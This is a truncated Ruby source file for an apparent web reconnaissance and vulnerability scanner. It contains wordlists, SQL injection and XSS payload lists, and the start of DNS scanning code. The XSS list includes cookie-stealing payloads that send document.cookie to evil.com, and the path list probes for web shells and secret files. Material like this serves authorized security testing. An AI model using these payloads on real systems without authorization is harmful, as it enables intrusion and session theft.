#!/usr/bin/env ruby
# =====================================================================
require 'socket'
require 'timeout'
require 'net/http'
require 'uri'
require 'json'
require 'openssl'
require 'resolv'
require 'thread'
require 'zlib'
require 'base64'
require 'ipaddr'
require 'open3'
require 'csv'
require 'digest'
require 'securerandom'
require 'cgi'
require 'fileutils'
require 'readline'

# =====================================================================
# CONFIGURATION SECTION (SEMUA WORDLIST TETAP ADA)
# =====================================================================

CONFIG = {
  # Scanning
  timeout: 3,
  threads: 50,
  user_agent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
  
  # Wordlists (SEMUA TETAP ADA)
  subdomain_wordlist: [
    # Common subdomains
    'www', 'mail', 'ftp', 'smtp', 'pop', 'imap', 'webmail', 'admin', 'administrator',
    'test', 'dev', 'development', 'staging', 'stage', 'prod', 'production', 'api',
    'secure', 'portal', 'blog', 'shop', 'store', 'ecommerce', 'cpanel', 'whm',
    'webdisk', 'ns1', 'ns2', 'ns3', 'ns4', 'dns', 'mx', 'dns1', 'dns2',
    'git', 'svn', 'vpn', 'proxy', 'firewall', 'router', 'gateway',
    'app', 'apps', 'application', 'web', 'webserver', 'server',
    'db', 'database', 'mysql', 'postgres', 'mongodb', 'redis',
    'files', 'file', 'download', 'uploads', 'media', 'static',
    'cdn', 'assets', 'images', 'img', 'video', 'stream',
    'auth', 'login', 'signin', 'account', 'user', 'users',
    'search', 'find', 'query', 'status', 'health', 'monitor',
    'backup', 'backups', 'archive', 'old', 'legacy', 'beta',
    'alpha', 'demo', 'sandbox', 'lab', 'research', 'testbed',
    'm', 'mobile', 'wap', 'i', 'international', 'global',
    'support', 'help', 'faq', 'docs', 'documentation', 'wiki',
    'forum', 'forums', 'community', 'chat', 'messenger', 'message',
    'news', 'blog', 'articles', 'posts', 'feed', 'rss',
    'shop', 'store', 'cart', 'checkout', 'payment', 'billing',
    'stats', 'statistics', 'analytics', 'metrics', 'reports',
    'tools', 'tool', 'utility', 'utilities', 'services', 'service',
    'api', 'api1', 'api2', 'api3', 'rest', 'soap', 'graphql',
    'ws', 'websocket', 'socket', 'push', 'notification',
    'cdn', 'cdn1', 'cdn2', 'akamai', 'cloudfront', 'fastly',
    'mail', 'mail1', 'mail2', 'smtp', 'pop3', 'imap', 'exchange',
    'ftp', 'ftp1', 'ftp2', 'sftp', 'ftps', 'filetransfer',
    'ssh', 'remote', 'console', 'terminal', 'shell',
    'vpn', 'vpn1', 'vpn2', 'openvpn', 'wireguard', 'ipsec',
    'proxy', 'proxy1', 'proxy2', 'squid', 'haproxy', 'nginx',
    'admin', 'admin1', 'admin2', 'administrator', 'root', 'superuser',
    'test', 'testing', 'qa', 'quality', 'staging', 'preprod',
    'dev', 'development', 'develop', 'developer', 'engineering',
    'internal', 'private', 'secure', 'security', 'auth', 'authentication'
  ],
  
  # Directory wordlist (SEMUA TETAP ADA)
  directories: [
    'admin', 'administrator', 'wp-admin', 'wp-login.php', 'wp-content',
    'phpmyadmin', 'myadmin', 'pma', 'mysql', 'database',
    'backup', 'backups', 'backup.zip', 'backup.tar', 'backup.sql',
    'config', 'configuration', 'config.php', 'config.inc.php',
    'logs', 'log', 'access.log', 'error.log', 'debug.log',
    'data', 'uploads', 'upload', 'files', 'images', 'assets',
    'private', 'secret', 'hidden', 'confidential', 'restricted',
    'cgi-bin', 'cgi', 'cgi-local', 'cgi-sys',
    'server-status', 'server-info', 'status', 'info',
    'tmp', 'temp', 'temporary', 'cache', 'cached',
    'includes', 'include', 'lib', 'library', 'libraries',
    'modules', 'module', 'plugins', 'plugin', 'extensions',
    'themes', 'theme', 'templates', 'template', 'skins',
    'js', 'javascript', 'css', 'stylesheets', 'fonts',
    'download', 'downloads', 'downloads.php', 'download.zip',
    'install', 'installation', 'setup', 'setup.php',
    'update', 'updates', 'upgrade', 'upgrades',
    'api', 'api/v1', 'api/v2', 'rest', 'rest-api',
    'oauth', 'oauth2', 'auth', 'authentication',
    'user', 'users', 'profile', 'profiles', 'account',
    'search', 'search.php', 'find', 'query',
    'feed', 'feeds', 'rss', 'atom', 'xml',
    'sitemap', 'sitemap.xml', 'sitemap_index.xml',
    'robots.txt', 'humans.txt', 'security.txt',
    '.git', '.git/config', '.git/HEAD', '.svn', '.hg',
    '.env', '.env.local', '.env.production',
    'wp-config.php', 'config.php', 'configuration.php',
    'database.php', 'db.php', 'settings.php',
    'backup.zip', 'backup.tar.gz', 'backup.rar',
    'dump.sql', 'database.sql', 'backup.sql',
    'error.log', 'debug.log', 'access.log',
    'test.php', 'info.php', 'phpinfo.php',
    'shell.php', 'cmd.php', 'c99.php', 'r57.php',
    'adminer.php', 'adminer', 'pma', 'phppgadmin',
    'webadmin', 'webadm', 'webmaster',
    'control', 'controlpanel', 'cp',
    'dashboard', 'dash', 'home', 'index',
    'portal', 'gateway', 'entrance',
    'signin', 'signup', 'login', 'logout',
    'register', 'registration', 'create',
    'password', 'passwd', 'reset', 'forgot',
    'verify', 'verification', 'confirm',
    'profile', 'myaccount', 'account',
    'settings', 'preferences', 'options',
    'help', 'support', 'contact', 'about',
    'faq', 'documentation', 'docs', 'wiki',
    'forum', 'forums', 'board', 'discussion',
    'blog', 'news', 'articles', 'posts',
    'shop', 'store', 'cart', 'checkout',
    'payment', 'billing', 'invoice',
    'stats', 'statistics', 'analytics',
    'tools', 'utilities', 'services',
    'api-docs', 'swagger', 'openapi',
    'graphql', 'graphiql', 'playground',
    'ws', 'websocket', 'socket.io',
    'webdav', 'dav', 'caldav', 'carddav',
    'ftp', 'sftp', 'ftps', 'filezilla',
    'ssh', 'telnet', 'vnc', 'rdp',
    'vpn', 'openvpn', 'wireguard',
    'proxy', 'squid', 'haproxy',
    'monitor', 'monitoring', 'nagios',
    'zabbix', 'cacti', 'grafana',
    'jenkins', 'jenkins/job', 'build',
    'gitlab', 'gitlab/users/sign_in',
    'bitbucket', 'bitbucket/account/signin',
    'github', 'github/login',
    'jira', 'jira/login.jsp',
    'confluence', 'confluence/login.action',
    'redmine', 'redmine/login',
    'sonarqube', 'sonarqube/sessions/new',
    'nexus', 'nexus/#login',
    'docker', 'docker/login',
    'kubernetes', 'kubernetes/dashboard',
    'portainer', 'portainer/#/auth',
    'wordpress', 'wp-login.php',
    'joomla', 'administrator',
    'drupal', 'user/login',
    'magento', 'admin',
    'prestashop', 'admin123',
    'opencart', 'admin',
    'laravel', 'login',
    'rails', 'users/sign_in',
    'django', 'admin/login',
    'spring', 'login',
    'node', 'login',
    'react', 'login',
    'angular', 'login',
    'vue', 'login',
    'php', 'phpinfo.php',
    'asp', 'login.aspx',
    'aspx', 'login.aspx',
    'jsp', 'login.jsp',
    'cfm', 'login.cfm',
    'pl', 'login.pl',
    'cgi', 'login.cgi',
    'py', 'login.py',
    'rb', 'login.rb',
    'go', 'login.go',
    'java', 'login.do',
    'net', 'login.aspx',
    'test', 'test.php',
    'demo', 'demo.php',
    'example', 'example.php',
    'sample', 'sample.php',
    'back', 'back.php',
    'old', 'old.php',
    'new', 'new.php',
    '2023', '2023.php',
    '2024', '2024.php',
    '2025', '2025.php',
    'archive', 'archive.php',
    'backup2023', 'backup2023.zip',
    'backup2024', 'backup2024.zip',
    'backup2025', 'backup2025.zip',
    'db_backup', 'db_backup.sql',
    'mysql_backup', 'mysql_backup.sql',
    'postgres_backup', 'postgres_backup.sql',
    'mongo_backup', 'mongo_backup.bson',
    'redis_backup', 'redis_backup.rdb',
    'elastic_backup', 'elastic_backup.json',
    'aws_backup', 'aws_backup.tar',
    'gcp_backup', 'gcp_backup.tar',
    'azure_backup', 'azure_backup.tar',
    'digitalocean_backup', 'digitalocean_backup.tar',
    'linode_backup', 'linode_backup.tar',
    'vultr_backup', 'vultr_backup.tar',
    'heroku_backup', 'heroku_backup.tar',
    'docker_backup', 'docker_backup.tar',
    'kubernetes_backup', 'kubernetes_backup.tar',
    'jenkins_backup', 'jenkins_backup.tar',
    'gitlab_backup', 'gitlab_backup.tar',
    'github_backup', 'github_backup.tar',
    'bitbucket_backup', 'bitbucket_backup.tar',
    'jira_backup', 'jira_backup.tar',
    'confluence_backup', 'confluence_backup.tar',
    'slack_backup', 'slack_backup.tar',
    'discord_backup', 'discord_backup.tar',
    'teams_backup', 'teams_backup.tar',
    'zoom_backup', 'zoom_backup.tar',
    'webex_backup', 'webex_backup.tar',
    'meet_backup', 'meet_backup.tar',
    'skype_backup', 'skype_backup.tar',
    'whatsapp_backup', 'whatsapp_backup.tar',
    'telegram_backup', 'telegram_backup.tar',
    'signal_backup', 'signal_backup.tar',
    'wire_backup', 'wire_backup.tar',
    'threema_backup', 'threema_backup.tar',
    'matrix_backup', 'matrix_backup.tar',
    'element_backup', 'element_backup.tar',
    'rocketchat_backup', 'rocketchat_backup.tar',
    'mattermost_backup', 'mattermost_backup.tar',
    'zulip_backup', 'zulip_backup.tar',
    'riot_backup', 'riot_backup.tar',
    'jitsi_backup', 'jitsi_backup.tar',
    'bigbluebutton_backup', 'bigbluebutton_backup.tar',
    'openfire_backup', 'openfire_backup.tar',
    'prosody_backup', 'prosody_backup.tar',
    'ejabberd_backup', 'ejabberd_backup.tar',
    'xmpp_backup', 'xmpp_backup.tar',
    'irc_backup', 'irc_backup.tar',
    'webrtc_backup', 'webrtc_backup.tar',
    'sip_backup', 'sip_backup.tar',
    'rtp_backup', 'rtp_backup.tar',
    'rtsp_backup', 'rtsp_backup.tar',
    'hls_backup', 'hls_backup.tar',
    'dash_backup', 'dash_backup.tar',
    'mpeg_backup', 'mpeg_backup.tar',
    'h264_backup', 'h264_backup.tar',
    'h265_backup', 'h265_backup.tar',
    'vp8_backup', 'vp8_backup.tar',
    'vp9_backup', 'vp9_backup.tar',
    'av1_backup', 'av1_backup.tar',
    'aac_backup', 'aac_backup.tar',
    'mp3_backup', 'mp3_backup.tar',
    'opus_backup', 'opus_backup.tar',
    'vorbis_backup', 'vorbis_backup.tar',
    'flac_backup', 'flac_backup.tar',
    'alac_backup', 'alac_backup.tar',
    'wav_backup', 'wav_backup.tar',
    'aiff_backup', 'aiff_backup.tar',
    'pcm_backup', 'pcm_backup.tar',
    'adpcm_backup', 'adpcm_backup.tar',
    'gsm_backup', 'gsm_backup.tar',
    'ulaw_backup', 'ulaw_backup.tar',
    'alaw_backup', 'alaw_backup.tar',
    'g711_backup', 'g711_backup.tar',
    'g722_backup', 'g722_backup.tar',
    'g723_backup', 'g723_backup.tar',
    'g726_backup', 'g726_backup.tar',
    'g728_backup', 'g728_backup.tar',
    'g729_backup', 'g729_backup.tar',
    'amr_backup', 'amr_backup.tar',
    'amrwb_backup', 'amrwb_backup.tar',
    'evrc_backup', 'evrc_backup.tar',
    'smv_backup', 'smv_backup.tar',
    'ilbc_backup', 'ilbc_backup.tar',
    'silk_backup', 'silk_backup.tar',
    'celt_backup', 'celt_backup.tar',
    'speex_backup', 'speex_backup.tar',
    'nellymoser_backup', 'nellymoser_backup.tar'
  ],
  
  # Ports to scan (TETAP ADA)
  common_ports: [
    21, 22, 23, 25, 53, 67, 68, 69, 80, 110, 111, 123, 135, 139, 143, 
    161, 162, 389, 443, 445, 465, 514, 587, 636, 993, 995, 1080, 1194,
    1433, 1521, 1723, 2049, 2082, 2083, 2086, 2087, 2095, 2096, 2181,
    2375, 2376, 2424, 2480, 2483, 2484, 3000, 3306, 3389, 3690, 4369,
    4444, 4500, 4567, 4848, 4899, 4993, 5000, 5001, 5432, 5601, 5672,
    5900, 5984, 6000, 6379, 6443, 6667, 7001, 7002, 7077, 7200, 7474,
    7687, 7777, 8000, 8005, 8009, 8080, 8081, 8088, 8090, 8091, 8100,
    8181, 8200, 8222, 8243, 8280, 8333, 8443, 8500, 8545, 8686, 8888,
    9000, 9001, 9042, 9060, 9080, 9090, 9091, 9100, 9160, 9200, 9300,
    9418, 9443, 9500, 9530, 9600, 9673, 9700, 9876, 9981, 9999, 10000,
    11211, 12345, 15672, 16010, 16379, 16992, 16993, 17000, 18888, 18983,
    19888, 20000, 20547, 20720, 22347, 23791, 24444, 24800, 25999, 27017,
    27018, 27345, 28015, 28017, 28201, 28784, 28785, 28786, 30000, 31001,
    32764, 35871, 37777, 41794, 41795, 42508, 42510, 44176, 44443, 44444,
    45514, 45678, 45824, 47001, 47002, 47557, 47808, 48080, 49152, 50000,
    50030, 50060, 50070, 50075, 50090, 50100, 50470, 50701, 51060, 51413,
    51960, 51965, 53571, 54138, 54321, 55050, 55553, 55554, 55555, 55600,
    56737, 56738, 57294, 57797, 58080, 60010, 60030, 60101, 61439, 62078,
    63333, 64623, 64680, 65000, 65389
  ],
  
  # ENHANCED Vulnerability payloads (DIPERBAIKI)
  sql_payloads: [
    # Basic injection tests
    "'",
    "\"",
    "';--",
    "\";--",
    "';#",
    "\";#",
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR '1'='1'#",
    "\" OR \"1\"=\"1",
    "\" OR \"1\"=\"1\"--",
    "' OR 1=1--",
    "\" OR 1=1--",
    "' OR 1=1#",
    "' OR 'a'='a",
    "' OR 'x'='x';--",
    
    # Union based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT 1,2,3--",
    "' UNION SELECT @@version,2,3--",
    "' UNION SELECT user(),database(),3--",
    
    # Error based
    "' AND (SELECT * FROM (SELECT(SLEEP(3)))a)--",
    "' AND SLEEP(3)--",
    "' OR SLEEP(3)--",
    "'; WAITFOR DELAY '00:00:03'--",
    "\"; WAITFOR DELAY '00:00:03'--",
    
    # Advanced payloads
    "admin' OR '1'='1",
    "admin'--",
    "admin'#",
    "1' ORDER BY 1--",
    "1' ORDER BY 10--",
    "' GROUP BY columnnames having 1=1--",
    "-1 UNION SELECT 1,@@version,3,4,5--"
  ],
  
  # ENHANCED XSS payloads (DIPERBAIKI)
  xss_payloads: [
    # Basic XSS
    "<script>alert('XSS')</script>",
    "<script>alert(document.domain)</script>",
    "<script>alert(document.cookie)</script>",
    
    # Event handlers
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror=alert(document.cookie)>",
    "<body onload=alert(1)>",
    "<svg onload=alert(1)>",
    "<iframe src=\"javascript:alert('XSS')\">",
    
    # Without tags
    "\" onmouseover=\"alert(1)",
    "' onmouseover='alert(1)'",
    "javascript:alert('XSS')",
    "javascript:alert(document.domain)",
    
    # Encoded
    "%3Cscript%3Ealert('XSS')%3C/script%3E",
    "&lt;script&gt;alert('XSS')&lt;/script&gt;",
    
    # Advanced
    "<img src=x oneonerrorrror=alert(1)>",
    "<svg><script>alert('XSS')</script></svg>",
    
    # Real-world scenarios
    "<script>fetch('http://evil.com/steal?cookie='+document.cookie)</script>",
    "<script>new Image().src='http://evil.com/?cookie='+document.cookie</script>"
  ],
  
  # Security headers to check (BARU)
  security_headers: [
    'X-Frame-Options',
    'X-Content-Type-Options',
    'X-XSS-Protection',
    'Strict-Transport-Security',
    'Content-Security-Policy',
    'Referrer-Policy'
  ],
  
  # Sensitive files (BARU)
  sensitive_files: [
    '.git/config',
    '.env',
    '.env.local',
    '.env.production',
    'config.php',
    'config.inc.php',
    'wp-config.php',
    'database.php',
    'settings.php',
    'web.config'
  ],
  
  # Reporting
  output_dir: 'ruby_recon_reports',
  colors: true
}

# =====================================================================
# UTILITY CLASSES DENGAN WARNA LEBIH BAGUS
# =====================================================================

class Console
  class << self
    # WARNA YANG LEBIH CERAH DAN MENARIK
    COLORS = {
      red: "\e[91m",        # Bright Red
      green: "\e[92m",      # Bright Green
      yellow: "\e[93m",     # Bright Yellow
      blue: "\e[94m",       # Bright Blue
      magenta: "\e[95m",    # Bright Magenta
      cyan: "\e[96m",       # Bright Cyan
      white: "\e[97m",      # Bright White
      
      dark_red: "\e[31m",
      dark_green: "\e[32m",
      dark_yellow: "\e[33m",
      dark_blue: "\e[34m",
      dark_magenta: "\e[35m",
      dark_cyan: "\e[36m",
      dark_white: "\e[37m",
      
      bg_red: "\e[41m",
      bg_green: "\e[42m",
      bg_yellow: "\e[43m",
      bg_blue: "\e[44m",
      bg_magenta: "\e[45m",
      
      bold: "\e[1m",
      underline: "\e[4m",
      blink: "\e[5m",
      reverse: "\e[7m",
      reset: "\e[0m"
    }
    
    def color(text, color_name, bg_color = nil)
      return text unless CONFIG[:colors]
      
      color_code = COLORS[color_name] || ""
      bg_code = bg_color ? COLORS[bg_color] : ""
      
      "#{color_code}#{bg_code}#{text}#{COLORS[:reset]}"
    end
    
    def print_status(msg)
      puts "[#{color('●', :cyan)}] #{color(msg, :cyan)}"
    end
    
    def print_good(msg)
      puts "[#{color('✓', :green)}] #{color(msg, :green)}"
    end
    
    def print_warning(msg)
      puts "[#{color('⚠', :yellow)}] #{color(msg, :yellow)}"
    end
    
    def print_error(msg)
      puts "[#{color('✗', :red)}] #{color(msg, :red)}"
    end
    
    def print_critical(msg)
      puts "[#{color('‼', :red, :bg_yellow)}] #{color(msg, :red, :bold)}"
    end
    
    def print_info(msg)
      puts "[#{color('ℹ', :blue)}] #{color(msg, :blue)}"
    end
    
    def print_success(msg)
      puts "[#{color('✅', :green)}] #{color(msg, :green, :bold)}"
    end
    
    def print_failure(msg)
      puts "[#{color('❌', :red)}] #{color(msg, :red, :bold)}"
    end
    
    def print_header(msg)
      puts "\n#{color('=' * 60, :magenta)}"
      puts color(msg.center(60), :cyan, :bold)
      puts color('=' * 60, :magenta)
    end
    
    def ask_yes_no(question, default = 'y')
      print "[#{color('?', :magenta)}] #{question} [#{default == 'y' ? color('Y/n', :green) : color('y/N', :green)}]: "
      response = gets.chomp.strip.downcase
      
      if response.empty?
        return default == 'y'
      end
      
      ['y', 'yes', 'true', '1'].include?(response)
    end
    
    def banner
      puts color("                                         
#{color('Ruby Security Assessment Framework v1.0', :magenta, :bold)}
#{color('Enhanced Reconnaissance & Vulnerability Scanner', :cyan)}

Support:
#{color('Developer: @XNoctra', :magenta, :bold)}
#{color('Community: t.me/Atlas4Sec', :magenta, :bold)}
      ", :cyan)
    end
    
    def progress_bar(current, total, width = 50)
      return unless CONFIG[:colors]
      percent = (current.to_f / total * 100).to_i
      filled = (width * percent / 100).to_i
      bar = color('█' * filled, :green) + color('░' * (width - filled), :dark_cyan)
      print "\r[#{bar}] #{percent}% (#{current}/#{total})"
      $stdout.flush
    end
    
    def clear_line
      print "\r\e[K"
    end
  end
end

# =====================================================================
# HTML REPORT TEMPLATE (TETAP SAMA)
# =====================================================================

class HTMLTemplate
  def self.generate_header(title)
    <<~HTML
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>#{title}</title>
        <style>
            :root {
                --primary-color: #3498db;
                --secondary-color: #2c3e50;
                --success-color: #27ae60;
                --warning-color: #f39c12;
                --danger-color: #e74c3c;
                --info-color: #3498db;
                --light-color: #f8f9fa;
                --dark-color: #343a40;
                --gray-color: #6c757d;
            }
            
            * {
                margin: 0;
                padding: 0;
                box-sizing: border-box;
            }
            
            body {
                font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
                line-height: 1.6;
                color: var(--dark-color);
                background: linear-gradient(135deg, #f5f7fa 0%, #c3cfe2 100%);
                padding: 20px;
                min-height: 100vh;
            }
            
            .container {
                max-width: 1400px;
                margin: 0 auto;
                background: white;
                border-radius: 15px;
                box-shadow: 0 10px 30px rgba(0,0,0,0.1);
                overflow: hidden;
            }
            
            header {
                background: linear-gradient(135deg, var(--secondary-color) 0%, var(--primary-color) 100%);
                color: white;
                padding: 40px;
                text-align: center;
                position: relative;
                overflow: hidden;
            }
            
            header::before {
                content: '';
                position: absolute;
                top: -50%;
                left: -50%;
                width: 200%;
                height: 200%;
                background: radial-gradient(circle, rgba(255,255,255,0.1) 1px, transparent 1px);
                background-size: 20px 20px;
                animation: float 20s linear infinite;
            }
            
            @keyframes float {
                0% { transform: translate(0, 0) rotate(0deg); }
                100% { transform: translate(-20px, -20px) rotate(360deg); }
            }
            
            header h1 {
                font-size: 2.8em;
                margin-bottom: 10px;
                position: relative;
                z-index: 1;
                text-shadow: 2px 2px 4px rgba(0,0,0,0.3);
            }
            
            header p {
                font-size: 1.1em;
                opacity: 0.9;
                position: relative;
                z-index: 1;
            }
            
            .meta-info {
                display: grid;
                grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
                gap: 15px;
                background: var(--secondary-color);
                color: white;
                padding: 20px 40px;
                font-size: 0.9em;
            }
            
            .meta-item {
                display: flex;
                flex-direction: column;
            }
            
            .meta-label {
                font-weight: 600;
                color: var(--primary-color);
                margin-bottom: 5px;
            }
            
            .meta-value {
                color: white;
            }
            
            .content {
                padding: 40px;
            }
            
            section {
                margin-bottom: 50px;
                padding: 25px;
                background: var(--light-color);
                border-radius: 10px;
                border-left: 5px solid var(--primary-color);
                transition: transform 0.3s, box-shadow 0.3s;
            }
            
            section:hover {
                transform: translateY(-5px);
                box-shadow: 0 5px 20px rgba(0,0,0,0.1);
            }
            
            h2 {
                color: var(--secondary-color);
                border-bottom: 3px solid var(--primary-color);
                padding-bottom: 15px;
                margin-bottom: 25px;
                font-size: 1.8em;
                display: flex;
                align-items: center;
                gap: 10px;
            }
            
            h2::before {
                content: '';
                display: inline-block;
                width: 10px;
                height: 30px;
                background: var(--primary-color);
                border-radius: 5px;
            }
            
            h3 {
                color: var(--secondary-color);
                margin: 20px 0 15px 0;
                font-size: 1.3em;
            }
            
            .summary-grid {
                display: grid;
                grid-template-columns: repeat(auto-fit, minmax(180px, 1fr));
                gap: 20px;
                margin-bottom: 30px;
            }
            
            .summary-card {
                background: white;
                padding: 25px;
                border-radius: 10px;
                text-align: center;
                border-left: 4px solid var(--primary-color);
                transition: transform 0.3s;
            }
            
            .summary-card:hover {
                transform: translateY(-5px);
            }
            
            .summary-card.critical { border-left-color: var(--danger-color); }
            .summary-card.high { border-left-color: var(--warning-color); }
            .summary-card.medium { border-left-color: #f1c40f; }
            .summary-card.low { border-left-color: var(--success-color); }
            .summary-card.info { border-left-color: var(--info-color); }
            
            .summary-card h3 {
                margin-top: 0;
                font-size: 1em;
                color: var(--gray-color);
            }
            
            .summary-value {
                font-size: 2.5em;
                font-weight: bold;
                margin: 10px 0;
            }
            
            .vulnerability-list {
                margin-top: 20px;
            }
            
            .vuln-item {
                background: white;
                border: 1px solid #dee2e6;
                border-radius: 8px;
                padding: 20px;
                margin-bottom: 15px;
                transition: all 0.3s;
                border-left: 4px solid var(--primary-color);
            }
            
            .vuln-item:hover {
                box-shadow: 0 5px 15px rgba(0,0,0,0.08);
                transform: translateX(5px);
            }
            
            .vuln-item.critical { border-left-color: var(--danger-color); }
            .vuln-item.high { border-left-color: var(--warning-color); }
            .vuln-item.medium { border-left-color: #f1c40f; }
            .vuln-item.low { border-left-color: var(--success-color); }
            
            .vuln-header {
                display: flex;
                justify-content: space-between;
                align-items: center;
                margin-bottom: 15px;
            }
            
            .vuln-severity {
                display: inline-block;
                padding: 5px 15px;
                border-radius: 20px;
                font-size: 0.8em;
                font-weight: bold;
                text-transform: uppercase;
                letter-spacing: 1px;
            }
            
            .severity-critical {
                background: var(--danger-color);
                color: white;
                box-shadow: 0 2px 5px rgba(231, 76, 60, 0.3);
            }
            
            .severity-high {
                background: var(--warning-color);
                color: white;
                box-shadow: 0 2px 5px rgba(243, 156, 18, 0.3);
            }
            
            .severity-medium {
                background: #f1c40f;
                color: #333;
                box-shadow: 0 2px 5px rgba(241, 196, 15, 0.3);
            }
            
            .severity-low {
                background: var(--success-color);
                color: white;
                box-shadow: 0 2px 5px rgba(39, 174, 96, 0.3);
            }
            
            .vuln-type {
                font-size: 1.2em;
                font-weight: bold;
                color: var(--secondary-color);
            }
            
            .vuln-details {
                margin-top: 10px;
            }
            
            .detail-item {
                margin-bottom: 8px;
                display: flex;
            }
            
            .detail-label {
                font-weight: 600;
                color: var(--gray-color);
                min-width: 120px;
            }
            
            .detail-value {
                color: var(--dark-color);
                flex: 1;
            }
            
            table {
                width: 100%;
                border-collapse: separate;
                border-spacing: 0;
                margin: 20px 0;
                border-radius: 10px;
                overflow: hidden;
                box-shadow: 0 0 20px rgba(0,0,0,0.05);
            }
            
            table th {
                background: linear-gradient(135deg, var(--primary-color) 0%, var(--secondary-color) 100%);
                color: white;
                padding: 15px;
                text-align: left;
                font-weight: 600;
                position: relative;
            }
            
            table th::after {
                content: '';
                position: absolute;
                left: 0;
                bottom: 0;
                width: 100%;
                height: 2px;
                background: rgba(255,255,255,0.2);
            }
            
            table td {
                padding: 15px;
                border-bottom: 1px solid #dee2e6;
                background: white;
            }
            
            table tr:last-child td {
                border-bottom: none;
            }
            
            table tr:hover td {
                background: #f8f9fa;
            }
            
            .port-open {
                color: var(--success-color);
                font-weight: bold;
            }
            
            .port-closed {
                color: var(--gray-color);
            }
            
            .tech-tag {
                display: inline-block;
                background: #e3f2fd;
                color: var(--primary-color);
                padding: 4px 12px;
                border-radius: 20px;
                margin: 3px;
                font-size: 0.85em;
                border: 1px solid #bbdefb;
            }
            
            pre {
                background: var(--secondary-color);
                color: #e0e0e0;
                padding: 20px;
                border-radius: 8px;
                overflow-x: auto;
                font-family: 'Consolas', 'Monaco', 'Courier New', monospace;
                margin: 15px 0;
                border-left: 4px solid var(--primary-color);
            }
            
            code {
                background: #f5f5f5;
                padding: 2px 6px;
                border-radius: 4px;
                font-family: 'Consolas', monospace;
                color: var(--danger-color);
            }
            
            .badge {
                display: inline-block;
                padding: 3px 8px;
                border-radius: 12px;
                font-size: 0.75em;
                font-weight: bold;
                margin-left: 10px;
            }
            
            .badge-success { background: var(--success-color); color: white; }
            .badge-warning { background: var(--warning-color); color: white; }
            .badge-danger { background: var(--danger-color); color: white; }
            .badge-info { background: var(--info-color); color: white; }
            
            footer {
                text-align: center;
                padding: 30px;
                color: var(--gray-color);
                border-top: 1px solid #dee2e6;
                margin-top: 50px;
                background: var(--light-color);
            }
            
            .timestamp {
                font-size: 0.9em;
                opacity: 0.8;
                margin-top: 10px;
            }
            
            .risk-meter {
                height: 10px;
                background: #e0e0e0;
                border-radius: 5px;
                margin: 15px 0;
                overflow: hidden;
            }
            
            .risk-fill {
                height: 100%;
                border-radius: 5px;
                transition: width 1s ease-in-out;
            }
            
            .risk-low { background: var(--success-color); }
            .risk-medium { background: var(--warning-color); }
            .risk-high { background: var(--danger-color); }
            .risk-critical { background: #8b0000; }
            
            @media (max-width: 768px) {
                .container {
                    margin: 10px;
                }
                
                header {
                    padding: 30px 20px;
                }
                
                header h1 {
                    font-size: 2em;
                }
                
                .content {
                    padding: 20px;
                }
                
                section {
                    padding: 20px;
                }
                
                .meta-info {
                    grid-template-columns: 1fr;
                    padding: 20px;
                }
                
                .summary-grid {
                    grid-template-columns: repeat(auto-fit, minmax(150px, 1fr));
                }
            }
            
            .scan-summary {
                background: white;
                padding: 25px;
                border-radius: 10px;
                margin-bottom: 30px;
                border: 1px solid #dee2e6;
            }
            
            .stats-grid {
                display: grid;
                grid-template-columns: repeat(auto-fit, minmax(150px, 1fr));
                gap: 15px;
                margin-top: 20px;
            }
            
            .stat-item {
                text-align: center;
                padding: 15px;
                background: var(--light-color);
                border-radius: 8px;
            }
            
            .stat-value {
                font-size: 2em;
                font-weight: bold;
                color: var(--primary-color);
            }
            
            .stat-label {
                font-size: 0.9em;
                color: var(--gray-color);
                margin-top: 5px;
            }
            
            .recommendations {
                background: #fff8e1;
                border-left-color: #ffc107;
                padding: 25px;
            }
            
            .recommendations ul {
                margin-left: 20px;
                margin-top: 15px;
            }
            
            .recommendations li {
                margin-bottom: 10px;
            }
        </style>
    </head>
    <body>
        <div class="container">
    HTML
  end
  
  def self.generate_footer
    <<~HTML
            <footer>
                <p>Generated by <strong>RubyRecon v1.0</strong> | Professional Security Assessment Tool</p>
                <p class="timestamp">Report generated on #{Time.now.strftime("%Y-%m-%d at %H:%M:%S")}</p>
                <p><em>⚠️ This report is for authorized security testing purposes only. Unauthorized scanning is illegal.</em></p>
            </footer>
        </div>
    </body>
    </html>
    HTML
  end
  
  def self.generate_risk_assessment(critical, high, medium, low)
    risk_level = if critical > 0
      { level: 'Critical', color: '#8b0000', width: 100 }
    elsif high > 0
      { level: 'High', color: '#e74c3c', width: 75 }
    elsif medium > 0
      { level: 'Medium', color: '#f39c12', width: 50 }
    elsif low > 0
      { level: 'Low', color: '#27ae60', width: 25 }
    else
      { level: 'None', color: '#2ecc71', width: 10 }
    end
    
    <<~HTML
    <div class="risk-assessment">
        <h3>Overall Risk Level: <span class="badge badge-#{risk_level[:level].downcase}">#{risk_level[:level]}</span></h3>
        <div class="risk-meter">
            <div class="risk-fill risk-#{risk_level[:level].downcase}" style="width: #{risk_level[:width]}%"></div>
        </div>
        <div style="display: flex; justify-content: space-between; margin-top: 5px;">
            <span>Low</span>
            <span>Medium</span>
            <span>High</span>
            <span>Critical</span>
        </div>
    </div>
    HTML
  end
end

# =====================================================================
# NETWORK SCANNER CLASS (TETAP SAMA)
# =====================================================================

class NetworkScanner
  def initialize(target)
    @target = target
    @results = {
      open_ports: [],
      services: {},
      dns_info: {},
      vulnerabilities: []
    }
  end
  
  def resolve_dns
    Console.print_status("Resolving DNS for #{@target}")
    
    begin
      ip = Resolv.getaddress(@target)
      @results[:ip_address] = ip
      Console.print_good("Resolved to: #{ip}")
      
      # Reverse DNS
      begin
        hostname = Resolv.getname(ip)
        @results[:reverse_dns] = hostname
        Console.print_good("Reverse DNS: #{hostname}")
      rescue
        Console.print_warning("No reverse DNS found")
      end
      
      # MX Records
      begin
        mx_records = Resolv::DNS.new.getresources(@target, Resolv::DNS::Resource::IN::MX)
        if mx_records.any?
          @results[:mx_records] = mx_records.map { |mx| mx.exchange.to_s }
